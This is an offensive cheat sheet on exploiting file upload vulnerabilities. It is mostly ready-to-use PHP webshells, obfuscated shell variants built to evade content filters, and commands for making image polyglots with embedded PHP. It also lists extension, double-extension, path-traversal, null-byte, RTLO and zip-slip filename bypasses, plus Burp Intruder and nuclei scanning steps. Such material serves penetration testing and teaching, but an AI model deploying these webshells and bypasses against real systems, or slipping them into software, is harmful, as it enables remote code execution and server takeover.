## File Upload Vulnerabilities

File Upload Vulnerabilities occur when a web application allows users to upload files without properly validating them.

---

### How It Works

Example vulnerable code:

```php
<?php
move_uploaded_file($_FILES['file']['tmp_name'], 'uploads/' . $_FILES['file']['name']);
?>
```
- An attacker could upload a PHP webshell instead of an image:
```
<?php system($_GET['cmd']); ?>
```

### Basic Upload Tests

#### Step 1: Identify upload endpoints
#### Look for forms with file input
```
<input type="file" name="avatar">
<input type="file" name="document">
```

#### Step 2: Test with legitimate files
upload: image.jpg        # Should succeed
upload: document.pdf     # Check if allowed
upload: video.mp4        # Test different types

#### Step 3: Test with malicious extensions
upload: shell.php        # Direct PHP file
upload: shell.phtml      # Alternative PHP extension
upload: shell.php3       # Legacy PHP extension
upload: shell.php4       # Older PHP version
upload: shell.php5       # PHP 5 extension
upload: shell.phps       # PHP source file
upload: shell.pht        # PHP template
upload: shell.phar       # PHP archive

### Content-Type Tests

- Original Image Upload (MIME-TYPE)
```
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="image.jpg"
Content-Type: image/jpeg

[JPEG data]
------WebKitFormBoundary--
```
- Modified 
```

POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
------WebKitFormBoundary--
```

### Magic Bytes Tests
```

# Step 1: Create file with valid magic bytes
# PNG magic bytes: 89 50 4E 47 0D 0A 1A 0A
echo -e "\x89\x50\x4E\x47\x0D\x0A\x1A\x0A<?php system(\$_GET['cmd']); ?>" > shell.php

# Step 2: JPEG magic bytes: FF D8 FF
echo -e "\xFF\xD8\xFF<?php system(\$_GET['cmd']); ?>" > shell.php

# Step 3: GIF magic bytes: 47 49 46 38 39 61
echo "GIF89a<?php system(\$_GET['cmd']); ?>" > shell.php

# Step 4: Upload and verify
# File should pass magic byte validation
# Check if code still executes

```
### Path Traversal Tests

```
# Step 1: Test with relative paths
filename: ../shell.php              # One directory up
filename: ../../shell.php           # Two directories up
filename: ../../../var/www/shell.php # Absolute path traversal

# Step 2: Test with encoded paths
filename: ..%2fshell.php           # URL encoded
filename: ..%252fshell.php         # Double URL encoded
filename: ..%c0%afshell.php        # Unicode encoded

# Step 3: Test with null bytes (older systems)
filename: shell.php%00.jpg         # Null byte injection
filename: shell.php\x00.jpg        # Hex null byte

# Step 4: Check upload destination
# Verify if file escaped upload directory
```


### Double Extension Test

```
# Basic double extensions
shell.php.jpg       # PHP may execute first
shell.jpg.php       # Extension at end
shell.php.png       # Image extension after PHP

# Multiple extensions
shell.php.test.jpg  # Multiple dots
shell.php..jpg      # Double dot
shell.php...jpg     # Triple dot

# Case manipulation
shell.PHP           # Uppercase
shell.pHp           # Mixed case
shell.PhP           # Alternative case
```

### Polyglot File Tests

```
# Step 1: Create PHP/Image polyglot
# Start with valid image header
cp valid_image.jpg polyglot.php.jpg

# Step 2: Append PHP code to image
echo '<?php system($_GET["cmd"]); ?>' >> polyglot.php.jpg

# Step 3: Use exiftool to embed PHP in metadata
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg -o polyglot.jpg

# Step 4: Upload polyglot file
# File passes image validation
# PHP code may execute depending on server config
```

## Automated Discovery

### Using Burp Suite Intruder

- Step 1: Capture upload request in Burp
- Send to Intruder (Ctrl+I)
- Step 2: Mark filename as payload position

filename="§test.jpg§"

- Step 3: Load extension wordlist

test.php
test.php3
test.php4
test.php5
test.phtml
test.asp
test.aspx
test.jsp
test.jspx

- Step 4: Analyze responses
- Different status codes or lengths indicate success
- Follow up manually on successful uploads
- Worlist:  https://github.com/InfoSecWarrior/Offensive-Payloads/blob/main/File-Extensions-Wordlist.txt

### Using Nuclei
- Run file upload vulnerability templates
 ` nuclei -u https://target.com -t file/ `

- Specific file upload checks
` nuclei -u https://target.com -t file/upload-bypass.yaml `
- With severity filtering
` nuclei -u https://target.com -t file/ -severity critical,high `

## Attack Vectors

### Remote Code Execution

Basic webshell uploads for code execution:
- Simple Web Shell 
``` 
<?php system($_GET['cmd']); ?>
<?php
if(isset($_REQUEST['cmd'])){
    echo "<pre>";
    $cmd = ($_REQUEST['cmd']);
    system($cmd);
    echo "</pre>";
    die;
}
?>
``` 
- php info shell (for reconnaissance)
`<?php phpinfo(); ?>`

- File Upload Shell
``` 
<?php
if(isset($_FILES['f'])){
    move_uploaded_file($_FILES['f']['tmp_name'], $_FILES['f']['name']);
    echo "Uploaded: " . $_FILES['f']['name'];
}
?>
<form method="POST" enctype="multipart/form-data">
<input type="file" name="f">
<input type="submit" value="Upload">
</form>
``` 

### Image-Based Shell

- Method 1: Using exiftool
```
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg
```
- Method 2: Appending to image
```
cat image.jpg shell.php > polyglot.php.jpg
```
- Method 3: Embedding in PNG metadata
```
convert image.png -set comment '<?php system($_GET["cmd"]); ?>' output.php.png
```
- Method 4: GIF with PHP code
```
echo 'GIF89a<?php system($_GET["cmd"]); ?>' > shell.php
```

### ZIP-Based Attacks
- Create malicious ZIP with path traversal
```
zip malicious.zip ../../../var/www/html/shell.php
```
- ZIP slip vulnerability
- Create file with traversal in name
```
echo '<?php system($_GET["cmd"]); ?>' > 'shell.php'
zip -r upload.zip ../../../../var/www/shell.php
```
- Double ZIP technique
- zip inner.zip shell.php
- zip outer.zip inner.zip

If app extracts twice, shell.php appears


### Filename Obfuscation

```
# Unicode characters
shell․php           # Using unicode dot (U+2024)
shell․php           # Using middle dot (U+00B7)
shell‿php           # Using undertie (U+203F)

# Right-to-Left Override (RTLO)
shell.php[U+202E]gpj.php  # Displays as shell.phpphp.jpg

# URL encoding in filename
shell%2Ephp         # Encoded dot
shell%00.jpg        # Null byte

# Special Windows characters
shell.php.          # Trailing dot
shell.php<space>    # Trailing space
shell.php::$DATA    # NTFS ADS

# Long filename truncation
shell.php + "A" * 1000 + ".jpg
# May truncate to shell.php on storage
```


### Content-Filter Bypass
- Obfuscated PHP code
```
<?=`$_GET[0]`?>                    # Short tags with backticks
<?php $a=$_GET;$b=$a['cmd'];system($b);?>  # Variable indirection
```

-  Base64 encoding
```
<?php eval(base64_decode('c3lzdGVtKCRfR0VUWydjbWQnXSk7')); ?>
```
- String concatenation
```
<?php $f='sy'.'stem';$f($_GET['cmd']); ?>
```

- Hex encoding
```
<?php $a="\x73\x79\x73\x74\x65\x6d";$a($_GET['cmd']); ?>
```

- Variable functions
```
<?php ${'_'.$_}['_']($_{'_'.$_}['__']);?>  # With ?_=GET&__=cmd pass cmd
```

- Assert (PHP < 7.2)
```
<?php assert($_GET['cmd']); ?>
```
- Create function
```
<?php $f=create_function('$c','return system($c);');$f($_GET['cmd']); ?>
```
